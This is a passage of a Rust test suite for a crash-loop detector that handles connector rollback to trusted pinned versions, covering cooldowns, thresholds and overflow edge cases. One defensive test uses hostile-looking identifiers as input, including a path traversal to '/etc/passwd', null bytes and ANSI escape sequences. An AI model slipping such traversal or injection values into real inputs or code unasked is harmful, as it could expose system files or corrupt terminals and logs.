        assert_eq!(c.cooldown_secs, 60);
    }

    #[test]
    fn error_display() {
        let e = CrashLoopError::ThresholdExceeded {
            connector_id: "c1".into(),
            count: 5,
            window_secs: 60,
        };
        assert!(e.to_string().contains("CLD_THRESHOLD_EXCEEDED"));
        assert!(e.to_string().contains("c1"));
    }

    #[test]
    fn error_codes_all_present() {
        assert_eq!(
            CrashLoopError::ThresholdExceeded {
                connector_id: "x".into(),
                count: 0,
                window_secs: 0
            }
            .code(),
            "CLD_THRESHOLD_EXCEEDED"
        );
        assert_eq!(
            CrashLoopError::NoKnownGood {
                connector_id: "x".into()
            }
            .code(),
            "CLD_NO_KNOWN_GOOD"
        );
        assert_eq!(
            CrashLoopError::PinUntrusted {
                connector_id: "x".into(),
                version: "v".into()
            }
            .code(),
            "CLD_PIN_UNTRUSTED"
        );
        assert_eq!(
            CrashLoopError::PinConnectorMismatch {
                expected_connector: "x".into(),
                pin_connector: "y".into()
            }
            .code(),
            "CLD_PIN_CONNECTOR_MISMATCH"
        );
        assert_eq!(
            CrashLoopError::CooldownActive {
                connector_id: "x".into(),
                remaining_secs: 10
            }
            .code(),
            "CLD_COOLDOWN_ACTIVE"
        );
    }

    #[test]
    fn in_cooldown_false_initially() {
        let det = CrashLoopDetector::new(config());
        assert!(!det.in_cooldown(100));
    }

    #[test]
    fn cooldown_remaining_zero_initially() {
        let det = CrashLoopDetector::new(config());
        assert_eq!(det.cooldown_remaining(100), 0);
    }

    #[test]
    fn rollback_decision_has_target() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        let decision = det
            .evaluate("conn-1", &events, Some(&trusted_pin()), 102, "tr1", "ts1")
            .unwrap();
        assert!(decision.rollback_target.is_some());
        assert_eq!(decision.rollback_target.unwrap().version, "1.0.0");
    }

    #[test]
    fn cooldown_active_at_exact_boundary() {
        let mut det = CrashLoopDetector::new(config());
        // Record enough crashes to trigger rollback
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        // Trigger rollback at epoch 102
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        let _ = det.evaluate("conn-1", &events, Some(&trusted_pin()), 102, "tr1", "ts1");
        // Cooldown is 30 secs: epoch 102 + 30 = 132.
        // At exactly 132, cooldown must still be active (fail-closed).
        assert!(
            det.in_cooldown_for("conn-1", 132),
            "cooldown must still be active at exact boundary"
        );
        // One second later, cooldown expires.
        assert!(!det.in_cooldown_for("conn-1", 133));
    }

    #[test]
    fn cooldown_math_saturates_near_u64_max() {
        let mut det = CrashLoopDetector::new(CrashLoopConfig {
            max_crashes: 1,
            window_secs: 1,
            cooldown_secs: 10,
        });
        det.last_rollback_epoch_by_connector
            .insert("conn-1".to_string(), u64::MAX - 5);

        // With saturating arithmetic, deadline clamps at u64::MAX.
        assert!(det.in_cooldown_for("conn-1", u64::MAX));
        assert_eq!(det.cooldown_remaining_for("conn-1", u64::MAX), 0);
        assert_eq!(det.cooldown_remaining_for("conn-1", u64::MAX - 2), 2);
    }

    #[test]
    fn crashes_are_isolated_per_connector() {
        let mut det = CrashLoopDetector::new(config());

        for i in 0..3 {
            let ev = crash("conn-a", "t", "oom-a");
            det.record_crash(&ev, 100 + i);
        }

        let ev_b = crash("conn-b", "t", "oom-b");
        det.record_crash(&ev_b, 102);

        let outcome_b = det
            .evaluate(
                "conn-b",
                std::slice::from_ref(&ev_b),
                Some(&trusted_pin()),
                102,
                "tr-b",
                "ts-b",
            )
            .unwrap();
        assert!(!outcome_b.triggered);
        assert_eq!(outcome_b.crash_count, 1);
    }

    #[test]
    fn pin_connector_mismatch_rejected() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-a", "t", "oom-a");
            det.record_crash(&ev, 100 + i);
        }

        let events: Vec<_> = (0..3).map(|_| crash("conn-a", "t", "oom-a")).collect();
        let err = det
            .evaluate(
                "conn-a",
                &events,
                Some(&trusted_pin_for("conn-b")),
                102,
                "tr-a",
                "ts-a",
            )
            .unwrap_err();
        assert_eq!(err.code(), "CLD_PIN_CONNECTOR_MISMATCH");
    }

    #[test]
    fn incidents_only_include_target_connector_events() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-a", "t", "oom-a");
            det.record_crash(&ev, 100 + i);
        }

        let mixed_events = vec![
            crash("conn-a", "t1", "oom-a"),
            crash("conn-b", "t2", "oom-b"),
        ];
        let _ = det
            .evaluate(
                "conn-a",
                &mixed_events,
                Some(&trusted_pin_for("conn-a")),
                102,
                "tr-a",
                "ts-a",
            )
            .unwrap();
        assert_eq!(det.incidents.len(), 1);
        assert_eq!(det.incidents[0].crash_events.len(), 1);
        assert_eq!(det.incidents[0].crash_events[0].connector_id, "conn-a");
    }

    #[test]
    fn rollback_clears_only_target_connector_window() {
        let mut det = CrashLoopDetector::new(config());

        for i in 0..3 {
            let ev = crash("conn-a", "t", "oom-a");
            det.record_crash(&ev, 100 + i);
        }
        for i in 0..2 {
            let ev = crash("conn-b", "t", "oom-b");
            det.record_crash(&ev, 100 + i);
        }

        let events_a: Vec<_> = (0..3).map(|_| crash("conn-a", "t", "oom-a")).collect();
        det.evaluate(
            "conn-a",
            &events_a,
            Some(&trusted_pin_for("conn-a")),
            102,
            "tr-a",
            "ts-a",
        )
        .unwrap();

        assert_eq!(det.crashes_in_window_for("conn-a", 102), 0);
        assert_eq!(det.crashes_in_window_for("conn-b", 102), 2);
    }

    #[test]
    fn incident_capacity_clamps_to_one() {
        let mut det = CrashLoopDetector::with_incident_capacity(config(), 0);

        for idx in 0..2 {
            for offset in 0..3 {
                let ev = crash("conn-1", "t", "oom");
                det.record_crash(&ev, 100 + (idx * 100) + offset);
            }
            let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
            det.evaluate(
                "conn-1",
                &events,
                Some(&trusted_pin()),
                102 + (idx * 100),
                &format!("tr{idx}"),
                "ts",
            )
            .unwrap();
        }

        assert_eq!(det.incidents.len(), 1);
        assert_eq!(det.incidents[0].trace_id, "tr1");
    }

    #[test]
    fn incident_history_evicts_oldest_first() {
        let mut det = CrashLoopDetector::with_incident_capacity(config(), 2);

        for idx in 0..3 {
            for offset in 0..3 {
                let ev = crash("conn-1", "t", "oom");
                det.record_crash(&ev, 100 + (idx * 100) + offset);
            }
            let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
            det.evaluate(
                "conn-1",
                &events,
                Some(&trusted_pin()),
                102 + (idx * 100),
                &format!("tr{idx}"),
                "ts",
            )
            .unwrap();
        }

        assert_eq!(det.incidents.len(), 2);
        assert_eq!(det.incidents[0].trace_id, "tr1");
        assert_eq!(det.incidents[1].trace_id, "tr2");
    }

    #[test]
    fn no_known_good_denial_records_incident_without_clearing_window() {
        let mut det = CrashLoopDetector::new(config());
        record_threshold_crashes(&mut det, "conn-deny", 100);
        let events = threshold_events("conn-deny");

        let err = det
            .evaluate("conn-deny", &events, None, 102, "tr-deny", "ts-deny")
            .unwrap_err();

        assert!(matches!(err, CrashLoopError::NoKnownGood { .. }));
        assert_eq!(det.crashes_in_window_for("conn-deny", 102), 3);
        assert_eq!(det.incidents.len(), 1);
        assert_eq!(det.incidents[0].trace_id, "tr-deny");
        assert!(!det.incidents[0].decision.rollback_allowed);
        assert!(det.incidents[0].decision.rollback_target.is_none());
    }

    #[test]
    fn untrusted_pin_denial_records_incident_without_clearing_window() {
        let mut det = CrashLoopDetector::new(config());
        record_threshold_crashes(&mut det, "conn-1", 100);
        let events = threshold_events("conn-1");

        let err = det
            .evaluate(
                "conn-1",
                &events,
                Some(&untrusted_pin()),
                102,
                "tr-untrusted",
                "ts-untrusted",
            )
            .unwrap_err();

        assert!(matches!(err, CrashLoopError::PinUntrusted { .. }));
        assert_eq!(det.crashes_in_window_for("conn-1", 102), 3);
        assert_eq!(det.incidents.len(), 1);
        assert!(!det.incidents[0].decision.rollback_allowed);
        assert!(det.incidents[0].decision.reason.contains("is untrusted"));
    }

    #[test]
    fn connector_mismatch_denial_keeps_target_crashes_for_retry() {
        let mut det = CrashLoopDetector::new(config());
        record_threshold_crashes(&mut det, "conn-a", 100);
        let events = threshold_events("conn-a");

        let err = det
            .evaluate(
                "conn-a",
                &events,
                Some(&trusted_pin_for("conn-b")),
                102,
                "tr-mismatch",
                "ts-mismatch",
            )
            .unwrap_err();

        assert!(matches!(
            err,
            CrashLoopError::PinConnectorMismatch {
                expected_connector,
                pin_connector
            } if expected_connector == "conn-a" && pin_connector == "conn-b"
        ));
        assert_eq!(det.crashes_in_window_for("conn-a", 102), 3);
        assert_eq!(det.incidents.len(), 1);
        assert!(!det.incidents[0].decision.rollback_allowed);
        assert!(
            det.incidents[0]
                .decision
                .rollback_target
                .as_ref()
                .is_some_and(|target| target.connector_id == "conn-b")
        );
    }

    #[test]
    fn cooldown_denial_records_incident_without_clearing_new_crashes() {
        let mut det = CrashLoopDetector::new(config());
        record_threshold_crashes(&mut det, "conn-1", 100);
        let events = threshold_events("conn-1");
        det.evaluate(
            "conn-1",
            &events,
            Some(&trusted_pin()),
            102,
            "tr-ok",
            "ts-ok",
        )
        .unwrap();

        record_threshold_crashes(&mut det, "conn-1", 110);
        let retry_events = threshold_events("conn-1");
        let err = det
            .evaluate(
                "conn-1",
                &retry_events,
                Some(&trusted_pin()),
                112,
                "tr-cooldown",
                "ts-cooldown",
            )
            .unwrap_err();

        assert!(matches!(
            err,
            CrashLoopError::CooldownActive {
                remaining_secs: 20,
                ..
            }
        ));
        assert_eq!(det.crashes_in_window_for("conn-1", 112), 3);
        assert_eq!(det.incidents.len(), 2);
        assert!(!det.incidents[1].decision.rollback_allowed);
        assert!(det.incidents[1].decision.rollback_target.is_none());
    }

    #[test]
    fn denied_incident_filters_mixed_connector_events() {
        let mut det = CrashLoopDetector::new(config());
        record_threshold_crashes(&mut det, "conn-a", 100);
        let mixed_events = vec![
            crash("conn-a", "t1", "oom-a"),
            crash("conn-b", "t2", "oom-b"),
            crash("conn-a", "t3", "oom-a"),
        ];

        let err = det
            .evaluate(
                "conn-a",
                &mixed_events,
                Some(&untrusted_pin_for("conn-a")),
                102,
                "tr-filter-denied",
                "ts-filter-denied",
            )
            .unwrap_err();

        assert!(matches!(err, CrashLoopError::PinUntrusted { .. }));
        assert_eq!(det.incidents.len(), 1);
        assert_eq!(det.incidents[0].crash_events.len(), 2);
        assert!(
            det.incidents[0]
                .crash_events
                .iter()
                .all(|event| event.connector_id == "conn-a")
        );
    }

    #[test]
    fn zero_threshold_without_pin_fails_closed() {
        let mut det = CrashLoopDetector::new(CrashLoopConfig {
            max_crashes: 0,
            window_secs: 60,
            cooldown_secs: 30,
        });

        let err = det
            .evaluate("conn-zero", &[], None, 100, "tr-zero", "ts-zero")
            .unwrap_err();

        assert!(matches!(err, CrashLoopError::NoKnownGood { .. }));
        assert_eq!(det.incidents.len(), 1);
        assert!(det.incidents[0].decision.triggered);
        assert!(!det.incidents[0].decision.rollback_allowed);
        assert_eq!(det.incidents[0].decision.crash_count, 0);
    }

    #[test]
    fn cooldown_for_other_connector_does_not_mask_pin_error() {
        let mut det = CrashLoopDetector::new(config());
        record_threshold_crashes(&mut det, "conn-a", 100);
        let events_a = threshold_events("conn-a");
        det.evaluate(
            "conn-a",
            &events_a,
            Some(&trusted_pin_for("conn-a")),
            102,
            "tr-a",
            "ts-a",
        )
        .unwrap();

        record_threshold_crashes(&mut det, "conn-b", 110);
        let events_b = threshold_events("conn-b");
        let err = det
            .evaluate(
                "conn-b",
                &events_b,
                Some(&trusted_pin_for("conn-a")),
                112,
                "tr-b",
                "ts-b",
            )
            .unwrap_err();

        assert!(matches!(err, CrashLoopError::PinConnectorMismatch { .. }));
        assert_eq!(det.crashes_in_window_for("conn-b", 112), 3);
        assert_eq!(det.incidents.len(), 2);
        assert!(!det.incidents[1].decision.rollback_allowed);
    }

    #[test]
    fn supplied_events_without_recorded_crashes_cannot_trigger() {
        let mut det = CrashLoopDetector::new(config());
        let supplied_events = threshold_events("conn-spoof");

        let decision = det
            .evaluate(
                "conn-spoof",
                &supplied_events,
                Some(&trusted_pin_for("conn-spoof")),
                100,
                "tr-spoof",
                "ts-spoof",
            )
            .expect("supplied audit events alone must not trip threshold");

        assert!(!decision.triggered);
        assert_eq!(decision.crash_count, 0);
        assert_eq!(det.incidents.len(), 1);
        assert_eq!(det.incidents[0].crash_events.len(), 3);
        assert!(!det.incidents[0].decision.rollback_allowed);
    }

    #[test]
    fn below_threshold_untrusted_pin_does_not_error() {
        let mut det = CrashLoopDetector::new(config());
        let event = crash("conn-1", "t1", "oom");
        det.record_crash(&event, 100);

        let decision = det
            .evaluate(
                "conn-1",
                &[event],
                Some(&untrusted_pin()),
                100,
                "tr-under-untrusted",
                "ts-under-untrusted",
            )
            .expect("untrusted pin is irrelevant below threshold");

        assert!(!decision.triggered);
        assert!(!decision.rollback_allowed);
        assert!(decision.rollback_target.is_none());
        assert_eq!(det.incidents.len(), 1);
    }

    #[test]
    fn cooldown_takes_precedence_over_missing_pin() {
        let mut det = CrashLoopDetector::new(config());
        record_threshold_crashes(&mut det, "conn-1", 100);
        let events = threshold_events("conn-1");
        det.evaluate(
            "conn-1",
            &events,
            Some(&trusted_pin()),
            102,
            "tr-first",
            "ts-first",
        )
        .expect("first rollback should succeed");

        record_threshold_crashes(&mut det, "conn-1", 110);
        let retry_events = threshold_events("conn-1");
        let err = det
            .evaluate("conn-1", &retry_events, None, 112, "tr-none", "ts-none")
            .expect_err("cooldown should fail before pin lookup");

        assert!(matches!(err, CrashLoopError::CooldownActive { .. }));
        assert_eq!(det.incidents.len(), 2);
        assert!(det.incidents[1].decision.reason.contains("cooldown active"));
        assert!(det.incidents[1].decision.rollback_target.is_none());
    }

    #[test]
    fn pin_connector_mismatch_takes_precedence_over_untrusted_pin() {
        let mut det = CrashLoopDetector::new(config());
        record_threshold_crashes(&mut det, "conn-a", 100);
        let events = threshold_events("conn-a");
        let mut wrong_pin = trusted_pin_for("conn-b");
        wrong_pin.trusted = false;

        let err = det
            .evaluate(
                "conn-a",
                &events,
                Some(&wrong_pin),
                102,
                "tr-mismatch-untrusted",
                "ts-mismatch-untrusted",
            )
            .expect_err("connector mismatch should fail before trust check");

        assert!(matches!(err, CrashLoopError::PinConnectorMismatch { .. }));
        assert_eq!(det.incidents.len(), 1);
        assert!(
            det.incidents[0]
                .decision
                .reason
                .contains("known-good pin targets connector")
        );
    }

    #[test]
    fn push_bounded_zero_capacity_clears_without_panic() {
        let mut incidents = vec![CrashLoopIncident {
            connector_id: "old".to_string(),
            crash_events: vec![],
            decision: RollbackDecision {
                connector_id: "old".to_string(),
                triggered: false,
                crash_count: 0,
                window_secs: 60,
                rollback_target: None,
                rollback_allowed: false,
                reason: "old".to_string(),
                trace_id: "tr-old".to_string(),
                timestamp: "ts-old".to_string(),
            },
            trace_id: "tr-old".to_string(),
        }];
        let new_incident = CrashLoopIncident {
            connector_id: "new".to_string(),
            crash_events: vec![],
            decision: RollbackDecision {
                connector_id: "new".to_string(),
                triggered: false,
                crash_count: 0,
                window_secs: 60,
                rollback_target: None,
                rollback_allowed: false,
                reason: "new".to_string(),
                trace_id: "tr-new".to_string(),
                timestamp: "ts-new".to_string(),
            },
            trace_id: "tr-new".to_string(),
        };

        push_bounded(&mut incidents, new_incident, 0);

        assert!(incidents.is_empty());
    }

    #[test]
    fn push_bounded_retains_latest_incidents_after_overflow() {
        let mut incidents = Vec::new();

        for idx in 0..4 {
            push_bounded(
                &mut incidents,
                CrashLoopIncident {
                    connector_id: format!("conn-{idx}"),
                    crash_events: vec![],
                    decision: RollbackDecision {
                        connector_id: format!("conn-{idx}"),
                        triggered: false,
                        crash_count: 0,
                        window_secs: 60,
                        rollback_target: None,
                        rollback_allowed: false,
                        reason: "bounded".to_string(),
                        trace_id: format!("tr-{idx}"),
                        timestamp: "ts".to_string(),
                    },
                    trace_id: format!("tr-{idx}"),
                },
                2,
            );
        }

        assert_eq!(incidents.len(), 2);
        assert_eq!(incidents[0].trace_id, "tr-2");
        assert_eq!(incidents[1].trace_id, "tr-3");
    }

    // ── Negative-path edge case tests for crash loop detection gaps ──

    #[test]
    fn test_crash_loop_with_maximum_crash_count_boundary() {
        // Test edge case: crash count at u32::MAX boundary
        let mut detector = CrashLoopDetector::new(CrashLoopConfig {
            max_crashes: u32::MAX,
            window_secs: 60,
            cooldown_secs: 30,
        });

        // Should handle maximum crash count without overflow
        let crash = CrashEvent {
            connector_id: "max-crashes".to_string(),
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            reason: "overflow test".to_string(),
        };

        detector.record_crash(&crash, 1000000);

        let decision = eval_rollback_decision(
            &mut detector,
            "max-crashes",
            1000000,
            "trace",
            &[trusted_pin()],
        );

        // Should not crash due to overflow
        assert!(
            !decision.triggered,
            "Should not trigger with single crash even with max threshold"
        );
        assert!(
            decision.crash_count < u32::MAX,
            "Crash count should be reasonable"
        );
    }

    #[test]
    fn test_crash_loop_with_zero_window_seconds() {
        // Test edge case: zero window duration
        let mut detector = CrashLoopDetector::new(CrashLoopConfig {
            max_crashes: 3,
            window_secs: 0, // Zero window
            cooldown_secs: 30,
        });

        let crash = CrashEvent {
            connector_id: "zero-window".to_string(),
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            reason: "zero window test".to_string(),
        };

        detector.record_crash(&crash, 1000000);

        let decision = eval_rollback_decision(
            &mut detector,
            "zero-window",
            1000000,
            "trace",
            &[trusted_pin()],
        );

        // Should handle zero window gracefully without division by zero
        assert_eq!(decision.window_secs, 0);
        assert!(
            !decision.triggered,
            "Zero window should effectively disable detection"
        );
    }

    #[test]
    fn test_crash_loop_with_empty_connector_id() {
        // Test edge case: empty connector ID
        let mut detector = CrashLoopDetector::new(config());

        let crash_empty_id = CrashEvent {
            connector_id: "".to_string(), // Empty connector ID
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            reason: "empty id test".to_string(),
        };

        detector.record_crash(&crash_empty_id, 1000000);

        let decision =
            eval_rollback_decision(&mut detector, "", 1000000, "trace", &[trusted_pin()]);

        // Should handle empty connector ID gracefully
        assert_eq!(decision.connector_id, "");
        assert!(
            !decision.rollback_allowed,
            "Empty connector ID should not allow rollback"
        );
    }

    #[test]
    fn test_crash_loop_with_invalid_timestamp_format() {
        // Test edge case: malformed timestamp strings
        let mut detector = CrashLoopDetector::new(config());

        let malformed_timestamps = [
            "",                            // Empty timestamp
            "invalid",                     // Non-ISO format
            "2026-13-45T99:99:99Z",        // Invalid date components
            "not-a-timestamp-at-all",      // Completely invalid
            "2026-01-01",                  // Missing time component
            "\0",                          // Null byte
            "2026-01-01T00:00:00Z\0extra", // Null byte in middle
        ];

        for (i, &bad_timestamp) in malformed_timestamps.iter().enumerate() {
            let crash = CrashEvent {
                connector_id: format!("malformed-{}", i),
                timestamp: bad_timestamp.to_string(),
                reason: "timestamp test".to_string(),
            };

            // Should not panic when recording crashes with bad timestamps
            detector.record_crash(&crash, 1000000);

            let decision = eval_rollback_decision(
                &mut detector,
                &format!("malformed-{}", i),
                1000000,
                "trace",
                &[trusted_pin_for(&format!("malformed-{}", i))],
            );

            // Should handle gracefully without crashing
            assert_eq!(decision.connector_id, format!("malformed-{}", i));
        }
    }

    #[test]
    fn test_crash_loop_with_extremely_large_window_duration() {
        // Test edge case: very large window duration that could cause overflow
        let mut detector = CrashLoopDetector::new(CrashLoopConfig {
            max_crashes: 3,
            window_secs: u64::MAX, // Maximum possible window
            cooldown_secs: 30,
        });

        let crash = CrashEvent {
            connector_id: "large-window".to_string(),
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            reason: "large window test".to_string(),
        };

        detector.record_crash(&crash, 1000000);

        let decision = eval_rollback_decision(
            &mut detector,
            "large-window",
            u64::MAX,
            "trace",
            &[trusted_pin()],
        );

        // Should handle extreme window size without overflow
        assert_eq!(decision.window_secs, u64::MAX);
        assert!(
            !decision.triggered,
            "Single crash should not trigger in very large window"
        );
    }

    #[test]
    fn test_crash_loop_with_pin_hash_collision_attempts() {
        // Test edge case: multiple pins with same hash but different trust levels
        let mut detector = CrashLoopDetector::new(config());

        record_threshold_crashes(&mut detector, "hash-collision", 1000000);

        let conflicting_pins = vec![
            KnownGoodPin {
                connector_id: "hash-collision".to_string(),
                version: "1.0.0".to_string(),
                pin_hash: "abc123".to_string(),
                trusted: true,
            },
            KnownGoodPin {
                connector_id: "hash-collision".to_string(),
                version: "2.0.0".to_string(),
                pin_hash: "abc123".to_string(), // Same hash!
                trusted: false,
            },
            KnownGoodPin {
                connector_id: "hash-collision".to_string(),
                version: "3.0.0".to_string(),
                pin_hash: "abc123".to_string(), // Same hash again!
                trusted: true,
            },
        ];

        let decision = eval_rollback_decision(
            &mut detector,
            "hash-collision",
            1000060,
            "trace",
            &conflicting_pins,
        );

        // Should handle hash collision gracefully and prefer trusted pins
        assert!(decision.triggered);
        if let Some(ref target) = decision.rollback_target {
            assert!(
                target.trusted,
                "Should prefer trusted pin even with hash collision"
            );
        }
    }

    #[test]
    fn test_crash_loop_with_concurrent_modification_simulation() {
        // Test edge case: simulate concurrent access patterns
        let mut detector = CrashLoopDetector::new(config());

        let connector_id = "concurrent-test";

        // Simulate rapid concurrent crash recording
        for i in 0..10 {
            let crash = CrashEvent {
                connector_id: connector_id.to_string(),
                timestamp: format!("2026-01-01T00:{}:00Z", i.min(59)),
                reason: format!("concurrent crash {}", i),
            };
            detector.record_crash(&crash, 1000000 + i as u64);
        }

        // Simulate concurrent evaluations
        let decision1 = eval_rollback_decision(
            &mut detector,
            connector_id,
            1000000,
            "trace1",
            &[trusted_pin()],
        );
        let decision2 = eval_rollback_decision(
            &mut detector,
            connector_id,
            1000001,
            "trace2",
            &[trusted_pin()],
        );

        // Should maintain consistency across concurrent-like operations
        assert_eq!(decision1.triggered, decision2.triggered);
        assert!(decision1.crash_count > 0 && decision2.crash_count > 0);
    }

    #[test]
    fn test_crash_loop_with_memory_pressure_simulation() {
        // Test edge case: behavior under memory pressure
        let mut detector = CrashLoopDetector::new(CrashLoopConfig {
            max_crashes: 3,
            window_secs: 60,
            cooldown_secs: 30,
        });

        // Create many crashes to potentially stress memory usage
        for i in 0..10000 {
            let crash = CrashEvent {
                connector_id: format!("connector-{}", i % 100), // Cycle through 100 connectors
                timestamp: format!(
                    "2026-01-01T{:02}:{:02}:{:02}Z",
                    i / 3600,
                    (i / 60) % 60,
                    i % 60
                ),
                reason: format!("memory pressure test crash {}", i),
            };
            detector.record_crash(&crash, 2_000_000);
        }

        // Should still function correctly under memory pressure
        let decision = eval_rollback_decision(
            &mut detector,
            "connector-0",
            2000000,
            "trace",
            &[trusted_pin_for("connector-0")],
        );

        assert_eq!(decision.connector_id, "connector-0");
        assert!(
            decision.crash_count > 0,
            "Should have recorded crashes for connector-0"
        );

        // Verify that incidents are bounded properly
        let incidents = &detector.incidents;
        assert!(
            incidents.len() <= DEFAULT_MAX_INCIDENTS,
            "Incidents should be bounded to prevent memory exhaustion"
        );
    }

    #[test]
    fn test_crash_loop_with_unicode_and_special_characters_in_ids() {
        // Test edge case: Unicode and special characters in identifiers
        let mut detector = CrashLoopDetector::new(config());

        let special_ids = [
            "connector-with-emoji-🚀",
            "connector/with/slashes",
            "connector with spaces",
            "connector\nwith\nnewlines",
            "connector\0with\0nulls",
            "connector-with-very-very-very-long-name-that-might-cause-issues-in-some-systems",
            "连接器-中文-名称",    // Chinese characters
            "コネクター-日本語",   // Japanese characters
            "соединитель-русский", // Cyrillic characters
        ];

        for special_id in &special_ids {
            let crash = CrashEvent {
                connector_id: special_id.to_string(),
                timestamp: "2026-01-01T00:00:00Z".to_string(),
                reason: "unicode test".to_string(),
            };

            // Should handle special characters without crashing
            detector.record_crash(&crash, 1000000);

            let pin = KnownGoodPin {
                connector_id: special_id.to_string(),
                version: "1.0.0".to_string(),
                pin_hash: "abc123".to_string(),
                trusted: true,
            };

            let decision =
                eval_rollback_decision(&mut detector, special_id, 1000000, "trace", &[pin]);

            // Should handle gracefully
            assert_eq!(decision.connector_id, *special_id);
        }
    }

    /// Comprehensive negative-path test module covering edge cases and attack vectors.
    ///
    /// These tests validate robustness against malicious inputs, resource exhaustion,
    /// timing attacks, and arithmetic edge cases in crash-loop detection logic.
    #[cfg(test)]
    mod crash_loop_detector_comprehensive_negative_tests {
        use super::*;

        #[test]
        fn unicode_injection_in_connector_identifiers_handled_safely() {
            let mut det = CrashLoopDetector::new(config());

            // Unicode control characters, NULL bytes, path traversal attempts
            let malicious_ids = vec![
                "conn\u{0000}null",
                "conn\u{200B}zero_width",
                "conn\u{FEFF}bom_injection",
                "conn/../../../etc/passwd",
                "conn\u{202E}rtl_override\u{202D}",
                "conn\x1B[H\x1B[2J", // ANSI escape sequences
            ];

            for malicious_id in &malicious_ids {
                let event = CrashEvent {
                    connector_id: malicious_id.to_string(),
                    timestamp: "2024-01-01T00:00:00Z".to_string(),
                    reason: "unicode_test".to_string(),
                };

                // Should handle gracefully without panics/crashes
                let count = det.record_crash(&event, 1000);
                assert_eq!(count, 1);

                // Queries should work normally
                assert!(!det.is_looping_for(malicious_id, 1000));
                assert_eq!(det.crashes_in_window_for(malicious_id, 1000), 1);
            }

            // Verify isolation - no cross-contamination between malicious IDs
            assert_eq!(det.crash_times_by_connector.len(), malicious_ids.len());
            for malicious_id in &malicious_ids {
                assert!(det.crash_times_by_connector.contains_key(*malicious_id));
            }
        }

        #[test]
        fn arithmetic_overflow_protection_in_timing_calculations() {
            let extreme_config = CrashLoopConfig {
                max_crashes: 1,
                window_secs: u64::MAX,
                cooldown_secs: u64::MAX,
            };
            let mut det = CrashLoopDetector::new(extreme_config.clone());

            // Test near u64::MAX boundaries. The three edge times all fall
            // inside one 60s window, so the recorded count accumulates
            // across iterations rather than resetting.
            let edge_times = vec![u64::MAX - 10, u64::MAX - 1, u64::MAX];

            for (idx, &edge_time) in edge_times.iter().enumerate() {
                let event = crash("overflow_conn", "ts", "edge_time_test");

                // Should use saturating arithmetic internally
                let count = det.record_crash(&event, edge_time);
                assert_eq!(count, u32::try_from(idx).unwrap_or(u32::MAX) + 1);

                // Window calculations should not overflow
                let cutoff = edge_time.saturating_sub(extreme_config.window_secs);
                assert!(cutoff <= edge_time); // Verify no underflow

                // Cooldown math should saturate properly
                det.last_rollback_epoch_by_connector
                    .insert("overflow_conn".to_string(), edge_time);
                let remaining = det.cooldown_remaining_for("overflow_conn", edge_time);
                assert!(remaining <= extreme_config.cooldown_secs);
            }
        }

        #[test]
        fn memory_exhaustion_through_massive_crash_history() {
            let mut det = CrashLoopDetector::new(config());

            // Simulate memory pressure attack with massive crash history
            let massive_connector_count = 10000;
            let crashes_per_connector = 100;

            for conn_idx in 0..massive_connector_count {
                let connector_id = format!("flood_conn_{conn_idx:05}");

                for crash_idx in 0..crashes_per_connector {
                    let event = CrashEvent {
                        connector_id: connector_id.clone(),
                        timestamp: format!("2024-01-01T00:{crash_idx:02}:00Z"),
                        reason: format!("memory_flood_reason_{crash_idx}"),
                    };

                    let base_time = 1000 + (conn_idx * 1000) + crash_idx;
                    det.record_crash(&event, base_time);
                }
            }

            // Verify bounded memory usage via sliding window. Querying at
            // u64::MAX would put every recorded epoch outside the 60s window
            // (correct behavior: the window is relative to `now`), so query
            // at the most recent recorded epoch instead.
            let last_recorded =
                1000 + (massive_connector_count - 1) * 1000 + (crashes_per_connector - 1);
            let total_crashes = det.crashes_in_window(last_recorded);
            assert!(total_crashes > 0);
            assert!(total_crashes < u32::MAX); // Should not overflow

            // Individual connector queries should remain efficient; query at
            // that connector's own last recorded epoch so the window is live.
            let sample_connector = "flood_conn_00500";
            let sample_last = 1000 + 500 * 1000 + (crashes_per_connector - 1);
            let sample_crashes = det.crashes_in_window_for(sample_connector, sample_last);
            assert!(sample_crashes > 0);
            assert!(sample_crashes <= crashes_per_connector as u32);
        }

        #[test]
        fn concurrent_operations_simulation_race_conditions() {
            let mut det = CrashLoopDetector::new(config());
            let connector_id = "race_conn";

            // Simulate concurrent crash recording and evaluation
            // (In real concurrency this would need proper synchronization)
            let mut events = Vec::new();

            // Rapid burst of crashes as if from concurrent threads
            for i in 0..10 {
                let event = CrashEvent {
                    connector_id: connector_id.to_string(),
                    timestamp: format!("race_time_{i}"),
                    reason: format!("concurrent_crash_{i}"),
                };
                events.push(event.clone());
                det.record_crash(&event, 1000 + i);
            }

            // Interleaved evaluation attempts during crash recording
            let pin = trusted_pin_for(connector_id);
            for eval_time in [1003, 1005, 1007, 1009] {
                let filtered_events: Vec<_> = events
                    .iter()
                    .filter(|e| e.connector_id == connector_id)
                    .cloned()
                    .collect();

                let result = det.evaluate(
                    connector_id,
                    &filtered_events,
                    Some(&pin),
                    eval_time,
                    &format!("race_trace_{eval_time}"),
                    &format!("race_ts_{eval_time}"),
                );

                // Should handle gracefully regardless of timing
                match result {
                    Ok(decision) => {
                        assert_eq!(decision.connector_id, connector_id);
                    }
                    Err(err) => {
                        // Valid error states during race conditions
                        assert!(matches!(
                            err,
                            CrashLoopError::CooldownActive { .. }
                                | CrashLoopError::ThresholdExceeded { .. }
                        ));
                    }
                }
            }
        }

        #[test]
        fn configuration_validation_extreme_edge_cases() {
            // Test configurations with extreme values
            let edge_configs = vec![
                CrashLoopConfig {
                    max_crashes: 0,
                    window_secs: 0,
                    cooldown_secs: 0,
                },
                CrashLoopConfig {
                    max_crashes: 1,
                    window_secs: 1,
                    cooldown_secs: 1,
                },
                CrashLoopConfig {
                    max_crashes: u32::MAX,
